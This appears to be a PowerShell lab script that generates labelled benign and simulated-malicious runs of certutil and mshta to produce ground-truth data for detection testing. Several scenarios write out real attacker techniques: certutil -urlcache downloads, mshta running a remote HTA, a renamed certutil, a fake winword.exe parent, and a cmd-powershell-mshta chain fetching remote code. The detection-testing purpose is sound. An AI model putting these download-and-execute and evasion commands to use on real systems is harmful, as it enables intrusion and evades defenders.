param([string]$HostIP="192.168.153.1",[int]$Repeat=20,[string]$Batch="batch1")
$lab="C:\D05_Lab"; $gt="$lab\logs\ground_truth.csv"
if(!(Test-Path $gt)){ "batch,run_id,scenario_id,label,iter,start_utc,end_utc,desc" | Out-File $gt -Encoding ascii }

function Proc($exe,$arg){
  $p = Start-Process $exe -ArgumentList $arg -PassThru -WindowStyle Hidden
  if(-not $p.WaitForExit(20000)){ Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue }
}
function Run($s,$i){
  $rid=[guid]::NewGuid().ToString().Substring(0,8)
  $st=(Get-Date).ToUniversalTime().ToString("o")
  try{ & $s.act }catch{}
  Start-Sleep 3
  Get-Process mshta,cu,winword -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
  $en=(Get-Date).ToUniversalTime().ToString("o")
  "$Batch,$rid,$($s.id),$($s.label),$i,$st,$en,`"$($s.desc)`"" | Out-File $gt -Append -Encoding ascii
  Remove-Item C:\Users\Public\m.txt,C:\Users\Public\m2.txt -ErrorAction SilentlyContinue
}

$url="http://${HostIP}:8000"
$dl ="-urlcache -split -f $url/marker.txt C:\Users\Public\m.txt"

$sc=@(
 @{id="B01";label="benign";desc="certutil -hashfile";act={ Proc "certutil.exe" "-hashfile $lab\samples\report.txt SHA256" }},
 @{id="B02";label="benign";desc="certutil -store My";act={ Proc "certutil.exe" "-store My" }},
 @{id="B03";label="benign";desc="certutil -encode (admin)";act={ Proc "certutil.exe" "-encode $lab\samples\report.txt $lab\out\r.b64" }},
 @{id="B04";label="benign";desc="mshta helpdesk.hta (Program Files)";act={ Proc "mshta.exe" "`"C:\Program Files\LabHelpdesk\helpdesk.hta`"" }},
 @{id="B05";label="benign";desc="mshta helpdesk.hta via cmd";act={ Proc "cmd.exe" "/c mshta.exe `"C:\Program Files\LabHelpdesk\helpdesk.hta`"" }},
 @{id="P01";label="malicious_sim";desc="mshta local hta via cmd";act={ Proc "cmd.exe" "/c mshta.exe $lab\samples\admin_tool.hta" }},
 @{id="P02";label="malicious_sim";desc="mshta remote hta";act={ Proc "mshta.exe" "$url/admin_tool.hta" }},
 @{id="P03";label="malicious_sim";desc="certutil urlcache download";act={ Proc "certutil.exe" $dl }},
 @{id="P04";label="malicious_sim";desc="certutil decode";act={ Proc "certutil.exe" "-decode $lab\samples\marker.b64 C:\Users\Public\m2.txt" }},
 @{id="V01";label="malicious_sim";desc="mshta case/spacing variant";act={ Proc "cmd.exe" "/c MsHtA.eXe   `"$lab\samples\admin_tool.hta`"" }},
 @{id="V02";label="malicious_sim";desc="certutil renamed copy";act={ Copy-Item C:\Windows\System32\certutil.exe C:\Users\Public\cu.exe -Force; Proc "C:\Users\Public\cu.exe" $dl }},
 @{id="V03";label="malicious_sim";desc="fake parent winword.exe -> certutil";act={ Copy-Item C:\Windows\System32\cmd.exe C:\Users\Public\winword.exe -Force; Proc "C:\Users\Public\winword.exe" "/c certutil.exe $dl" }},
 @{id="V04";label="malicious_sim";desc="chain cmd -> powershell -> mshta remote";act={ Proc "cmd.exe" "/c powershell -NoProfile -c `"mshta.exe $url/admin_tool.hta`"" }}
)

1..$Repeat | ForEach-Object {
  $i=$_
  foreach($s in ($sc | Get-Random -Count $sc.Count)){ Run $s $i }
  Write-Host "Done iteration $i/$Repeat"
}
certutil -urlcache * delete | Out-Null